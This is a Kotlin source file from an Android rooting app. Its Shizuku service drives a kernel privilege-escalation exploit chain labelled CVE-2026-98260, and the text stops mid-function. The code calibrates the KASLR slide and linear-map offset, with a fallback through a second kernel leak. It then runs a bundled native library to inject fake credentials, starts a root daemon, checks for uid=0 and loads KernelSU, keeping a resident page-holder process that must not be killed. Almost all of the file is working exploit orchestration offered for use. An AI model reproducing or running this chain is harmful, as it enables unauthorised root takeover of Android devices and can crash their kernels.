package com.GhostKey.app.shizuku

import android.content.Context
import android.os.Process
import android.util.Log
import com.GhostKey.app.data.ek.EkConfigGen
import com.GhostKey.app.device.PrivilegeGate
import com.GhostKey.app.ksu.KsudStage
import com.GhostKey.app.native.NativeContract
import com.GhostKey.app.native.NativeContract.Stage
import roro.stellar.shared.nativepayload.NativePayload
import java.io.ByteArrayOutputStream
import java.io.File
import java.io.RandomAccessFile
import java.lang.Process as JavaProcess
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean

/**
 * Shizuku 用户服务：承载完整的 CVE-2026-98260 利用链路。
 *
 * 链路严格对齐 PC 参考实现 run.py：
 *   [1/9] 检测设备（宿主 ExploitEngine 已做）
 *   [2/9] 匹配内核条目（宿主已做，blob 经 AIDL 传入）
 *   [3/9] 编译（APK 预编译）
 *   [4/9] 推送（原生体已在 APK 内，ksud 从 assets 解压）
 *   [5/9] 校准：calibrate-a(slide) -> calibrate-b(page_offset)
 *   [6/9] 等待负载降低
 *   [7/9] 注入：exploit --slide .. --page-offset ..
 *   [8/9] 验证：su -c id => uid=0(root)
 *   [9/9] KSU 接管：经 rootd(uid=0) 执行 late-load
 */
class Cve98260UserService(private val context: Context) : ICve98260UserService.Stub() {

    private val running = AtomicBoolean(false)

    @Volatile private var exploitProcess: JavaProcess? = null

    /** P1 停止请求：每个阶段边界与等待循环都检查它。 */
    @Volatile private var stopRequested = false

    /** 正在运行的注入前标定步骤；仅在注入开始前可被停止请求杀掉。 */
    @Volatile private var currentStep: JavaProcess? = null

    /** 注入一旦开始，holder 钉住被回收的 cred 页：绝不对任何原生进程发信号。 */
    @Volatile private var injectionStarted = false

    /** TimerRoot 独立 Native 链路成功后同样保留其 resident holder。 */
    @Volatile private var timerRootResident = false

    /** 本轮 rootd 的 socket 路径（每轮唯一，经 PC98260_SOCK 传给原生体） */
    @Volatile private var socketPath: String = ROOT_SOCK

    /** 本轮 rootd 的 stop 文件路径（每轮唯一，经 PC98260_STOP_FILE 传给原生体） */
    @Volatile private var stopFilePath: String = File(WORK_DIR, "rootd.stop").absolutePath

    companion object {
        private const val TAG = "Cve98260UserService"
        private const val STATUS_MARKER = NativeContract.STATUS_MARKER
        private const val WORK_DIR = "/data/local/tmp/cve98260-app"

        /** 与 pc98260_rootd.c 的 ROOT_SOCK 默认值一致（仅作回退/清理旧文件用） */
        private const val ROOT_SOCK = "/data/local/tmp/pc98260-root.sock"
        private const val ROOTD_MARKER = "C98260_ROOTD_READY=1"

        /**
         * E4：日志尾扫上限。旧实现只扫末 32KB，若就绪/失败标记写入较早、其后日志
         * 超过 32KB 就会漏判。日志文件每轮开始时被截断（见 runChain 的 writeText("")），
         * 因此从头扫描不会命中上一轮残留；上限仅用于兜住异常超大日志。
         */
        private const val TAIL_SCAN_MAX = 4 * 1024 * 1024

        private const val CALIB_A_TIMEOUT_SEC = 180L
        private const val CALIB_B_TIMEOUT_SEC = 240L
        private const val INJECT_TIMEOUT_SEC = 300L
        private const val VERIFY_TIMEOUT_SEC = 30L
        private const val KSU_TIMEOUT_SEC = 180L

        /**
         * 一个子步骤超时的返回码（区别于正常的非 0 退出码）。
         *
         * 超时时**不杀进程**，只返回这个值：该类进程可能已经 fork 出钉住受害页的
         * AIO holder 子进程，SIGKILL 会让 pin 塌陷并 panic（见 [4] 段注释）。
         */
        private const val RC_STEP_TIMEOUT = -9

        /** 安全退场：等待 rootd 优雅退出的超时 */
        private const val ROOTD_STOP_TIMEOUT_SEC = 30L

        /** 安全退场：等待 exploit 父进程退出的超时 */
        private const val EXPLOIT_EXIT_TIMEOUT_SEC = 20L

        private const val RESULT_SLIDE = "slide.txt"
        private const val RESULT_PAGE_OFFSET = "page_offset.txt"
        private const val RESULT_PAGE_OFFSET_SCORE = "page_offset.score"

        /** ekcore（ExtractKit 第二实现）的工作目录与 stage 脚本输出。 */
        private const val EK_DIR = "/data/local/tmp/extract-kit"
        private const val STAGE_OUT_PATH = "/data/local/tmp/ksu_stage.out"
        private const val TIMER_ROOT_DIR = "/data/local/tmp/timerroot-app"
        private const val TIMER_ROOT_LOG = "/data/local/tmp/timer.log"

        private val HEX_RE = Regex("^0x[0-9a-fA-F]+$")

        private fun stageIndex(stage: String): Int = NativeContract.Stage.indexOf(stage)
    }

    override fun executeExploit(
        profileBlob: ByteArray?,
        managerPackage: String?,
        managerKsudPath: String?,
        safetyMask: Int,
        callback: ICve98260Callback?,
    ) {
        if (!running.compareAndSet(false, true)) {
            callback?.onLog("<s> error: another exploit process is already running")
            callback?.onComplete(1)
            return
        }

        Thread({
            stopRequested = false
            injectionStarted = false
            currentStep = null
            val code = try {
                runChain(profileBlob, managerPackage.orEmpty(), managerKsudPath.orEmpty(), safetyMask, callback)
            } catch (e: Exception) {
                Log.e(TAG, "execution failed", e)
                runCatching { callback?.onLog("<s> error: ${e.message}") }
                1
            }
            runCatching { callback?.onComplete(code) }
            running.set(false)
        }, "c98260-runner").start()
    }

    /**
     * ExtractKit ekcore 第二实现（CVE-2026-98260，MIT 引擎）。
     * cfgBlob = EXKCFG01 device.cfg（宿主 EkConfigGen 生成）；
     * ksud 只来自所选管理器：managerKsudPath 必须是包内原始路径
     * （self-only stage 脚本拒绝包外 hint，也不做 /data/local/tmp/ksud 副本）。
     */
    override fun executeEkcore(
        cfgBlob: ByteArray?,
        managerPackage: String?,
        managerKsudPath: String?,
        safetyMask: Int,
        callback: ICve98260Callback?,
    ) {
        if (!running.compareAndSet(false, true)) {
            callback?.onLog("<s> error: another exploit process is already running")
            callback?.onComplete(1)
            return
        }
        Thread({
            stopRequested = false
            injectionStarted = false
            currentStep = null
            val code = try {
                runEkcoreChain(cfgBlob, managerPackage.orEmpty(), managerKsudPath.orEmpty(), safetyMask, callback)
            } catch (e: Exception) {
                Log.e(TAG, "ekcore execution failed", e)
                runCatching { callback?.onLog("<s> error: ${e.message}") }
                1
            }
            runCatching { callback?.onComplete(code) }
            running.set(false)
        }, "ekcore-runner").start()
    }

    /**
     * TimerRoot 独立 Native backend。
     *
     * The conf is staged verbatim and consumed by libtimerroot.so. The native
     * process owns its own timer/rootd lifecycle, so successful injection is
     * left resident just like the existing GhostKey holder.
     */
    override fun executeTimerRoot(
        confText: ByteArray?,
        managerPackage: String?,
        managerKsudPath: String?,
        safetyMask: Int,
        callback: ICve98260Callback?,
    ) {
        if (!running.compareAndSet(false, true)) {
            callback?.onLog("<s> error: another exploit process is already running")
            callback?.onComplete(1)
            return
        }
        Thread({
            stopRequested = false
            injectionStarted = false
            timerRootResident = false
            currentStep = null
            val code = try {
                runTimerRootChain(
                    confText,
                    managerPackage.orEmpty(),
                    managerKsudPath.orEmpty(),
                    safetyMask,
                    callback,
                )
            } catch (e: Exception) {
                Log.e(TAG, "TimerRoot execution failed", e)
                runCatching { callback?.onLog("<s> error: ${e.message}") }
                1
            }
            runCatching { callback?.onComplete(code) }
            running.set(false)
        }, "timerroot-runner").start()
    }

    private fun runTimerRootChain(
        confText: ByteArray?,
        managerPackage: String,
        managerKsudPath: String,
        safetyMask: Int,
        callback: ICve98260Callback?,
    ): Int {
        val gate = PrivilegeGate.checkService()
        require(gate.ok) { "not shell/root uid (${gate.uid})" }
        val self = File("/proc/self/status").readText()
        require(Regex("(?m)^Seccomp:\\s*0$").containsMatchIn(self)) {
            "seccomp not disabled (Shizuku UserService filtered)"
        }
        require(confText != null && confText.isNotEmpty()) { "empty TimerRoot conf" }
        callback?.onLog("<s> TimerRoot backend selected: independent libtimerroot.so")
        callback?.onLog("<s> Shizuku ready: uid=${gate.uid} seccomp=0")

        val workDir = File(TIMER_ROOT_DIR).apply {
            require(isDirectory || mkdirs()) { "failed to create TimerRoot work dir: $absolutePath" }
        }
        val nativeLib = NativePayload.extractToFile(
            context,
            "libtimerroot.so",
            File(workDir, "libtimerroot.so"),
        )
        val confFile = File(workDir, "timer.conf").apply {
            writeBytes(confText!!)
            setReadable(true, false)
        }
        val logFile = File(TIMER_ROOT_LOG).apply { writeText("") }
        val preProbe = suProbe(workDir, emptyMap())
        val preModuleLive = modulesHasKernelsu()
        val ksud = resolveKsud(managerPackage, managerKsudPath, callback)
        if (ksud == null) {
            callback?.onLog("<s> error: TimerRoot requires the ksud from the workbench-selected Root manager")
            callback?.onProgress(stageIndex(Stage.KSU), "failed")
            return 2
        }
        runCatching {
            File("/data/local/tmp/ksud.pkg").writeText(
                "$managerPackage|${ksud.absolutePath}\n",
            )
        }
        callback?.onLog("<s> TimerRoot ksud staged: ${ksud.absolutePath}")

        val env = baseEnv(workDir, ksud) + mapOf(
            "TIMER_ROOT_WORKDIR" to workDir.absolutePath,
            "TIMER_ROOT_SAFETY_MASK" to safetyMask.toString(),
        )
        val tailer = Thread({ relayLog(logFile, callback) }, "timerroot-tailer").apply {
            isDaemon = true
            start()
        }
        try {
            callback?.onProgress(stageIndex(Stage.INJECT), "running")
            injectionStarted = true
            val proc = startProcess(
                listOf(nativeLib.absolutePath, "--conf", confFile.absolutePath, "fake"),
                File("/data/local/tmp"),
                env,
                logFile,
                null,
            )
            var freshMarker = false
            val deadline = System.currentTimeMillis() + INJECT_TIMEOUT_SEC * 1000
            while (System.currentTimeMillis() < deadline) {
                if (stopRequested) return stoppedAfterInjection(callback)
                freshMarker = tailContains(logFile, "KSU_LOADED") ||
                    tailContains(logFile, "ROOTD_READY=1") ||
                    tailContains(logFile, "[+] cred writes landed") ||
                    tailContains(logFile, "uid=0(root)")
                if (freshMarker) break
                if (!proc.isAlive) {
                    break
                }
                Thread.sleep(500)
            }
            if (!freshMarker) {
                val rc = runCatching { proc.exitValue() }.getOrDefault(-1)
                callback?.onLog("<s> error: TimerRoot exited/timeout without fresh success marker (rc=$rc)")
                callback?.onProgress(stageIndex(Stage.INJECT), "failed")
                return 4
            }
            callback?.onProgress(stageIndex(Stage.INJECT), "ok")

            callback?.onProgress(stageIndex(Stage.VERIFY), "running")
            var probe = ""
            for (attempt in 1..8) {
                if (stopRequested) return stoppedAfterInjection(callback)
                probe = suProbe(workDir, env)
                if (suWorks(probe)) break
                if (attempt < 8) Thread.sleep(1500)
            }
            callback?.onLog("<b> TimerRoot su -c id => ${probe.ifEmpty { "<empty>" }}")
            val moduleLive = modulesHasKernelsu()
            val freshChain = tailContains(logFile, "ROOTD_READY=1") ||
                tailContains(logFile, "[+] cred writes landed")
            val freshRoot = suWorks(probe) && freshChain
            callback?.onProgress(stageIndex(Stage.VERIFY), if (freshRoot) "ok" else "failed")
            callback?.onProgress(stageIndex(Stage.KSU), if (moduleLive || freshRoot) "ok" else "failed")
            if (!freshRoot) {
                callback?.onLog(
                    "<s> error: TimerRoot fresh root not confirmed " +
                        "(preRoot=${preProbe.contains("uid=0(root)")}, preModule=$preModuleLive)",
                )
                return 5
            }
            timerRootResident = true
            callback?.onLog("<b> TimerRoot fresh handoff/root verified (module=$moduleLive)")
            callback?.onLog("<s> TimerRoot native holder remains resident; reboot is the cleanup boundary")
            return 0
        } finally {
            tailer.interrupt()
            runCatching { tailer.join(800) }
        }
    }


    private fun runChain(
        profileBlob: ByteArray?,
        managerPackage: String,
        managerKsudPath: String,
        safetyMask: Int,
        callback: ICve98260Callback?,
    ): Int {
        val gate = PrivilegeGate.checkService()
        require(gate.ok) { "not shell/root uid (${gate.uid})" }
        val self = File("/proc/self/status").readText()
        require(Regex("(?m)^Seccomp:\\s*0$").containsMatchIn(self)) {
            "seccomp not disabled (Shizuku UserService filtered)"
        }
        callback?.onLog("<s> Shizuku ready: uid=${gate.uid} seccomp=0")

        val workDir = File(WORK_DIR).apply {
            require(isDirectory || mkdirs()) { "failed to create work dir: $absolutePath" }
        }
        val nativeLib = NativePayload.extractToFile(
            context,
            "libcve98260.so",
            File(workDir, "libcve98260.so"),
        )
        val logFile = File(workDir, ".cve98260_native.log").apply { writeText("") }
        val roundId = System.currentTimeMillis()
        socketPath = File(workDir, "root-$roundId.sock").absolutePath
        stopFilePath = File(workDir, "root-$roundId.stop").absolutePath
        File(workDir, RESULT_SLIDE).delete()
        File(workDir, RESULT_PAGE_OFFSET).delete()
        File(workDir, RESULT_PAGE_OFFSET_SCORE).delete()

        val safetyScript = stageSafetyScript(workDir, callback)
        val ksud = resolveKsud(managerPackage, managerKsudPath, callback)
        if (ksud == null) {
            callback?.onLog("<s> error: GhostKey requires the ksud from the workbench-selected Root manager")
            callback?.onProgress(stageIndex(Stage.KSU), "failed")
            return 2
        }
        callback?.onLog("<s> ksud: ${ksud.absolutePath}")

        val env = baseEnv(workDir, ksud) + safetyEnv("CVE98260_YH_", safetyMask) +
            (safetyScript?.let { mapOf("CVE98260_YH_SAFETY_SCRIPT" to it.absolutePath) } ?: emptyMap())

        val tailer = Thread({ relayLog(logFile, callback) }, "c98260-tailer").apply {
            isDaemon = true
            start()
        }

        try {
            //
            //
            //
            //
            val stale = residualNativePids()
            if (stale.isNotEmpty()) return resolveResidual(stale, workDir, env, callback)
            callback?.onLog("<b> cleaning up stale sockets and stop files")
            val staleFailed = cleanupStale(workDir)
            if (staleFailed > 0) {
                callback?.onLog(
                    "<s> stale cleanup: $staleFailed node(s) still present " +
                        "(unlink denied while SELinux is Enforcing)",
                )
            }

            if (stopRequested) return stopped(callback)
            callback?.onProgress(stageIndex(Stage.CALIB_A), "running")
            val rcA = runStep(
                listOf(nativeLib.absolutePath, "calibrate-a"),
                workDir, env, logFile, profileBlob, CALIB_A_TIMEOUT_SEC,
            )
            var slide = readResult(workDir, RESULT_SLIDE)
            if (stopRequested) return stopped(callback)
            if (slide == null) {
                // ExtractKit 98937 泄漏标定回退（仅 KASLR，不提权）：
                // 由 conf blob 生成 calib-only device.cfg → calibrate-c → 解析 SLIDE=。
                slide = runCalibrateCFallback(nativeLib, workDir, env, logFile, profileBlob, callback)
            }
            if (slide == null) {
                callback?.onLog("<s> error: calib_a failed to solve KASLR slide (rc=$rcA), abort")
                callback?.onProgress(stageIndex(Stage.CALIB_A), "failed")
                return 2
            }
            callback?.onLog("<b> KASLR slide = $slide")
            callback?.onProgress(stageIndex(Stage.CALIB_A), "ok")

            if (stopRequested) return stopped(callback)
            callback?.onProgress(stageIndex(Stage.CALIB_B), "running")
            val rcB = runStep(
                listOf(nativeLib.absolutePath, "calibrate-b", "--slide", slide),
                workDir, env, logFile, profileBlob, CALIB_B_TIMEOUT_SEC,
            )
            val pageOffset = readResult(workDir, RESULT_PAGE_OFFSET)
            if (pageOffset == null) {
                callback?.onLog("<s> error: calib_b failed to solve page_offset (rc=$rcB), abort")
                callback?.onProgress(stageIndex(Stage.CALIB_B), "failed")
                return 3
            }
            val score = runCatching {
                File(workDir, RESULT_PAGE_OFFSET_SCORE).readText().trim()
            }.getOrDefault("?")
            callback?.onLog("<b> linear map base = $pageOffset (confidence $score)")
            if (score == "fallback") {
                callback?.onLog("<s> warn: page_offset not verified, fell back to profile default")
            }
            callback?.onProgress(
                stageIndex(Stage.CALIB_B),
                if (score == "fallback") "degraded" else "ok",
            )

            if (stopRequested) return stopped(callback)
            waitIdle()
            if (stopRequested) return stopped(callback)

            callback?.onProgress(stageIndex(Stage.INJECT), "running")
            injectionStarted = true
            val proc = startProcess(
                listOf(
                    nativeLib.absolutePath, "exploit",
                    "--slide", slide,
                    "--page-offset", pageOffset,
                    "--daemon-exit",
                ),
                workDir, env, logFile, profileBlob,
            )
            // holder 绝不可杀：不注册进 exploitProcess（destroy() 会杀它）。
            // conf 链与 ekcore 同一策略：fake-cred 页持有者常驻，杀 = panic；
            // 成功路径父进程 --daemon-exit 自退，失败路径 holder 宁可常驻也不杀。
            recordOomScoreAdj(processPid(proc), callback)
            callback?.onLog("<b> injection started (pid held by native), waiting for rootd...")

            if (!waitForRootd(logFile, INJECT_TIMEOUT_SEC * 1000)) {
                if (stopRequested) return stoppedAfterInjection(callback)
                callback?.onLog("<s> error: rootd not ready in time, injection failed")
                callback?.onProgress(stageIndex(Stage.INJECT), "failed")
                return 4
            }
            callback?.onProgress(stageIndex(Stage.INJECT), "ok")
            callback?.onLog("<s> rootd ready, temporary root channel established")

            if (!verifyTemporaryRoot(nativeLib, workDir, env, callback)) {
                if (stopRequested) return stoppedAfterInjection(callback)
                callback?.onProgress(stageIndex(Stage.VERIFY), "failed")
                return 5
            }
            if (stopRequested) return stoppedAfterInjection(callback)

            val ksuLive = ksuTakeover(nativeLib, workDir, env, logFile, profileBlob, ksud, callback)

            //
            //
            if (ksuLive) {
                callback?.onLog("<b> KernelSU provides the real root channel")
                callback?.onLog(
                    "<s> native daemon (page holder + rootd) stays resident by design, " +
                        "same as the PC reference implementation",
                )
            } else {
                callback?.onLog(
                    "<s> warn: KSU takeover not confirmed, " +
                        "keeping temporary root channel (exploit process stays alive)",
                )
            }
            return 0
        } finally {
            tailer.interrupt()
            runCatching { tailer.join(800) }
        }
    }

    /**
     * ekcore 链（ExtractKit fake-cred + ksud late-load 一体）：
     *   残留守卫 → boot_id 一次开机守卫 → 部署 device.cfg / self-only stage 脚本 /
     *   safe_mode 文件旗标 → ekcore fake → KSU_LOADED / [+]done+模块 判成功 →
     *   su -c id 复核 → 记录 boot_id。
     *
     * 成功后 fake-cred 页持有者**永不退出**（杀 = panic）：不注册进 exploitProcess，
     * destroy() 不会碰它；下一轮由残留守卫短路（复用 KernelSU root 或要求重启）。
     */
    private fun runEkcoreChain(
        cfgBlob: ByteArray?,
        managerPackage: String,
        managerKsudPath: String,
        safetyMask: Int,
        callback: ICve98260Callback?,
    ): Int {
        val gate = PrivilegeGate.checkService()
        require(gate.ok) { "not shell/root uid (${gate.uid})" }
        val self = File("/proc/self/status").readText()
        require(Regex("(?m)^Seccomp:\\s*0$").containsMatchIn(self)) {
            "seccomp not disabled (Shizuku UserService filtered)"
        }
        callback?.onLog("<s> Shizuku ready: uid=${gate.uid} seccomp=0")

        if (!EkConfigGen.isValidCfgBlob(cfgBlob)) {
            callback?.onLog("<s> error: invalid device.cfg blob (magic/count/size), refuse to run")
            return 2
        }
        if (managerPackage.isBlank()) {
            callback?.onLog("<s> error: no root manager selected; ekcore only loads ksud from the selected manager")
            return 2
        }
        val workDir = File(WORK_DIR).apply {
            require(isDirectory || mkdirs()) { "failed to create work dir: $absolutePath" }
        }
        val nativeLib = NativePayload.extractToFile(
            context,
            "libcve98260.so",
            File(workDir, "libcve98260.so"),
        )
        val ekDir = File(EK_DIR).apply {
            require(isDirectory || mkdirs()) { "failed to create ek dir: $absolutePath" }
        }
        val safetyScript = stageSafetyScript(ekDir, callback)
        val logFile = File(workDir, ".ekcore_native.log").apply { writeText("") }
        val stageOut = File(STAGE_OUT_PATH).apply { runCatching { writeText("") } }

        val env = baseEnv(workDir, null) + buildMap {
            put("EXTRACTKIT_MGR", managerPackage)
            put("EXTRACTKIT_STAGE", File(ekDir, "ksu_stage.sh").absolutePath)
            put("EXTRACTKIT_SAFE_MODE", "1")
            if (managerKsudPath.isNotBlank()) put("EXTRACTKIT_KSUD_PATH", managerKsudPath)
            put("EXTRACTKIT_YH_SAFE_FLAG", if (safetyMask and 1 != 0) "1" else "0")
            put("EXTRACTKIT_YH_STOP_RISKDETECT", if (safetyMask and 2 != 0) "1" else "0")
            put("EXTRACTKIT_YH_RMMOD_GUARD", if (safetyMask and 4 != 0) "1" else "0")
            if (safetyScript != null) put("EXTRACTKIT_YH_SAFETY", safetyScript.absolutePath)
        }

        // 残留守卫（与 conf 链同语义）：holder 还活着时复用现有 root 或中止要求重启。
        val stale = residualNativePids()
        if (stale.isNotEmpty()) return resolveResidual(stale, workDir, env, callback)

        // boot_id 一次开机守卫（移植上游 ExtractEngine）：同 boot 已成功 → 拒绝二次注入。
        val bootId = currentBootId()
        val guardFile = File(workDir, "ek_boot_ok")
        if (bootId != null && runCatching { guardFile.readText().trim() }.getOrNull() == bootId) {
            callback?.onLog("<s> error: ekcore already succeeded in this boot (boot_id=$bootId)")
            callback?.onLog("<s> reboot the device before running again (re-injection risks panic)")
            return 9
        }

        val tailer = Thread({ relayLog(logFile, callback) }, "ekcore-tailer").apply {
            isDaemon = true
            start()
        }
        try {
            // 部署 device.cfg；清掉陈旧副本/ hint，防止 payload 读到别的内核的表。
            File("/data/local/tmp/device.cfg").delete()
            File(ekDir, "device.cfg").writeBytes(cfgBlob!!)
            File("/data/local/tmp/ksu.cli").delete()

            // self-only stage 脚本（与 UHIDRoot 共享同一份资产；GPL 脚本以独立资产分发）。
            val stageOk = runCatching {
                val target = File(ekDir, "ksu_stage.sh")
                context.assets.open("uhidroot_stage/ksu_stage.sh").use { input ->
                    target.outputStream().use { input.copyTo(it) }
                }
                target.setExecutable(true, false)
                target.setReadable(true, false)
                target.length() > 0L
            }.getOrDefault(false)
            if (!stageOk) {
                callback?.onLog("<s> error: failed to stage ksu_stage.sh from assets")
                return 2
            }
            // safe_mode 文件旗标：execve 会清环境，文件才是可靠通道。
            // 装载前临时 disable /data/adb/modules/*，成功/失败都由脚本恢复。
            val safeFlag = File(ekDir, "safe_mode")
            runCatching { safeFlag.delete(); safeFlag.createNewFile() }

            if (managerKsudPath.isBlank()) {
                callback?.onLog(
                    "<s> warn: selected manager [$managerPackage] has no ksud path; " +
                        "stage script will scan the package lib itself",
                )
            } else {
                callback?.onLog("<s> ksud hint (in-package): $managerKsudPath")
            }
            callback?.onLog("<b> device.cfg staged (${cfgBlob.size} bytes), safe_mode armed")

            if (stopRequested) return stopped(callback)
            waitIdle()
            if (stopRequested) return stopped(callback)
            callback?.onProgress(stageIndex(Stage.INJECT), "running")
            injectionStarted = true
            val proc = startProcess(
                listOf(nativeLib.absolutePath, "ekcore", "fake"),
                ekDir, env, logFile, null,
            )
            // holder 绝不可杀：不注册进 exploitProcess（destroy() 会杀它）。
            recordOomScoreAdj(processPid(proc), callback)
            callback?.onLog("<b> ekcore injection started (fake-cred + ksud late-load), waiting for KSU_LOADED...")

            val failure = waitEkcoreOutcome(proc, logFile, stageOut, INJECT_TIMEOUT_SEC * 1000)
            if (failure != null) {
                if (stopRequested) return stoppedAfterInjection(callback)
                callback?.onLog("<s> error: ekcore injection failed: $failure")
                callback?.onProgress(stageIndex(Stage.INJECT), "failed")
                return 4
            }
            if (stopRequested) return stoppedAfterInjection(callback)
            callback?.onProgress(stageIndex(Stage.INJECT), "ok")

            // 复核：su -c id（KSU 域 uid=0），与 conf 链 ksuRootLive 同判据。
            callback?.onProgress(stageIndex(Stage.VERIFY), "running")
            var probe = ""
            for (attempt in 1..8) {
                if (stopRequested) break
                probe = suProbe(workDir, env)
                if (suWorks(probe)) break
                Thread.sleep(1500)
            }
            callback?.onLog("<b> su -c id => ${probe.ifEmpty { "<empty>" }}")
            val moduleLive = modulesHasKernelsu()
            val ksuLive = moduleLive || suWorks(probe)
            if (stopRequested) {
                if (bootId != null && ksuLive) runCatching { guardFile.writeText(bootId) }
                return stoppedAfterInjection(callback)
            }
            callback?.onProgress(stageIndex(Stage.VERIFY), if (suWorks(probe)) "ok" else "degraded")
            callback?.onProgress(stageIndex(Stage.KSU), if (ksuLive) "ok" else "failed")
            if (!ksuLive) {
                callback?.onLog("<s> error: KernelSU not confirmed after ekcore (module=$moduleLive)")
                return 5
            }
            if (bootId != null) runCatching { guardFile.writeText(bootId) }
            callback?.onLog("<b> KernelSU provides the real root channel (module=$moduleLive)")
            callback?.onLog(
                "<s> fake-cred page holder stays resident by design; reboot to clean (never kill it)",
            )
            return 0
        } finally {
            tailer.interrupt()
            runCatching { tailer.join(800) }
        }
    }

    /**
     * 等 ekcore 结果：null = 成功，否则失败原因。
     * 成功判据：stage 脚本 KSU_LOADED（权威早标记），或 payload [+] done 且
     * /proc/modules 已有 kernelsu（[+] done 本身不代表 KSU 装载成功）。
     * 超时不杀进程（holder 可能已钉住 cred 页）。
     */
    private fun waitEkcoreOutcome(proc: JavaProcess, logFile: File, stageOut: File, timeoutMs: Long): String? {
        val deadline = System.currentTimeMillis() + timeoutMs
        while (System.currentTimeMillis() < deadline) {
            if (stopRequested) return "stop requested by user"
            if (tailContains(stageOut, "KSU_LOADED")) return null
            val stop = tailMatch(logFile, Regex("CHAIN_STOP:[A-Za-z0-9_]+"))
            if (stop != null) return stop
            if (tailContains(logFile, "[+] done")) {
                return if (modulesHasKernelsu()) null
                else "payload finished but kernelsu module absent (see $STAGE_OUT_PATH)"
            }
            if (!proc.isAlive) {
                val rc = runCatching { proc.exitValue() }.getOrDefault(-1)
                return "ekcore exited rc=$rc without success markers"
            }
            Thread.sleep(500)
        }
        return "timeout after ${timeoutMs / 1000}s (holder left alive; not killed)"
    }

    /**
     * conf 链 calib_a 失败时的 calibrate-c 回退（仅 KASLR 标定，不提权）：
     * 由 308B conf blob 生成 calib-only device.cfg → calibrate-c → 解析 SLIDE=。
     * 用完即删 cfg，避免遗留影响后续 ekcore 轮次。
     */
    private fun runCalibrateCFallback(
        nativeLib: File,
        workDir: File,
        env: Map<String, String>,
        logFile: File,
        profileBlob: ByteArray?,
        callback: ICve98260Callback?,
    ): String? {
        val cfg = EkConfigGen.calibOnlyCfgFromConfBlob(profileBlob) ?: return null
        callback?.onLog("<s> calib_a failed; falling back to calibrate-c (CVE-2026-98937 leak, calibration only)")
        val ekDir = File(EK_DIR).apply { mkdirs() }
        val cfgFile = File(ekDir, "device.cfg")
        return try {
            File("/data/local/tmp/device.cfg").delete()
            cfgFile.writeBytes(cfg)
            val rcC = runStep(
                listOf(nativeLib.absolutePath, "calibrate-c"),
                workDir, env, logFile, null, CALIB_A_TIMEOUT_SEC,
            )
            val slide = tailMatch(logFile, Regex("(?m)^SLIDE=(0x[0-9a-fA-F]+)[ \\t]*$"))
            if (slide == null) {
                callback?.onLog("<s> calibrate-c fallback failed (rc=$rcC)")
                null
            } else {
                callback?.onLog("<b> calibrate-c solved KASLR slide = $slide")
                slide
            }
        } catch (e: Exception) {
            callback?.onLog("<s> calibrate-c fallback error: ${e.message}")
            null
        } finally {
            runCatching { cfgFile.delete() }
        }
    }

    private fun currentBootId(): String? =
        runCatching { File("/proc/sys/kernel/random/boot_id").readText().trim() }
            .getOrNull()?.takeIf { it.isNotEmpty() }

    /** 日志尾扫（TAIL_SCAN_MAX）内取第一个正则匹配值。 */
    private fun tailMatch(file: File, regex: Regex): String? {
        val len = file.length()
        if (len <= 0L) return null
        val from = (len - TAIL_SCAN_MAX).coerceAtLeast(0L)
        val n = (len - from).toInt()
        val buf = ByteArray(n)
        runCatching {
            RandomAccessFile(file, "r").use { h ->
                h.seek(from)
                var got = 0
                while (got < n) {
                    val r = h.read(buf, got, n - got)
                    if (r <= 0) break
                    got += r
                }
            }
        }.getOrElse { return null }
        return regex.find(String(buf, Charsets.UTF_8))?.value
    }

    /**
     * R1：[4] 段的残留进程处置决策（从 [runChain] 抽出，仅搬家不改行为）。
     *
     * 返回本轮应直接结束的退出码：
     *   0 = 残留存在但 KernelSU 已是活跃 root 提供方 → 复用现有 root，跳过重新注入；
     *   8 = 残留存在且没有任何可用 root → 中止本轮，要求重启后再跑。
     * 调用点仅在 stale 非空时进入，因此必然终结本轮。
     */
    private fun resolveResidual(
        stale: List<Int>,
        workDir: File,
        env: Map<String, String>,
        callback: ICve98260Callback?,
    ): Int {
        if (ksuRootLive(workDir, env)) {
            callback?.onLog(
                "<s> detected residual native process(es) " +
                    "[${stale.joinToString(",")}] but KernelSU already provides root",
            )
            callback?.onLog("<b> reusing existing KernelSU root; skipping re-exploitation")
            return 0
        }
        callback?.onLog(
            "<s> error: previous round left native process(es) [${stale.joinToString(",")}]",
        )
        callback?.onLog(
            "<s> error: they still pin the pages holding the injected cred " +
                "(the set includes the AIO holder children from hold_aio_children)",
        )
        callback?.onLog(
            "<s> error: killing them would drop that pin and panic the kernel, " +
                "so this round is aborted instead of cleared",
        )
        callback?.onLog("<s> reboot the device, then run the pipeline again")
        return 8
    }

    /**
     * R1：[8] 段 root 验证（从 [runChain] 抽出，仅搬家不改行为）。
     *
     * rootd 虽已打印就绪，但 accept 队列/凭据落位仍可能有毫秒级延迟，单次失败
     * 就判死会把「差 200ms」误报成「提权失败」，故重试若干次。
     */
    private fun verifyTemporaryRoot(
        nativeLib: File,
        workDir: File,
        env: Map<String, String>,
        callback: ICve98260Callback?,
    ): Boolean {
        callback?.onProgress(stageIndex(Stage.VERIFY), "running")
        var idOut = ""
        for (attempt in 1..8) {
            if (stopRequested) break
            idOut = runCapture(
                listOf(nativeLib.absolutePath, "su", "-c", "id"),
                workDir, env, VERIFY_TIMEOUT_SEC,
            ).trim()
            if (idOut.contains("uid=0(root)")) break
            if (attempt == 1) {
                callback?.onLog("<s> first verify failed: ${idOut.ifEmpty { "<empty>" }}, retrying")
            }
            Thread.sleep(1500)
        }
        callback?.onLog("<b> su -c id => ${idOut.ifEmpty { "<empty>" }}")
        if (!idOut.contains("uid=0(root)")) {
            callback?.onLog("<s> error: temporary root verify failed (socket=$socketPath)")
            return false
        }
        callback?.onProgress(stageIndex(Stage.VERIFY), "ok")
        callback?.onLog("<s> temporary root verified")
        return true
    }

    /**
     * R1：[9] 段 KernelSU 接管（从 [runChain] 抽出，仅搬家不改行为）。
     * 返回 KSU 是否已经成为可用的正规 root 通道。
     */
    private fun ksuTakeover(
        nativeLib: File,
        workDir: File,
        env: Map<String, String>,
        logFile: File,
        profileBlob: ByteArray?,
        ksud: File,
        callback: ICve98260Callback?,
    ): Boolean {
        callback?.onProgress(stageIndex(Stage.KSU), "running")
        val rcK = runStep(
            listOf(nativeLib.absolutePath, "ksu-takeover"),
            workDir, env, logFile, profileBlob, KSU_TIMEOUT_SEC,
        )
        val moduleLive = modulesHasKernelsu()
        val probe0 = suProbe(workDir, env)
        var independentSu = suWorks(probe0)
        callback?.onLog("<s> independent su => ${probe0.ifEmpty { "<empty>" }}")
        if (moduleLive) {
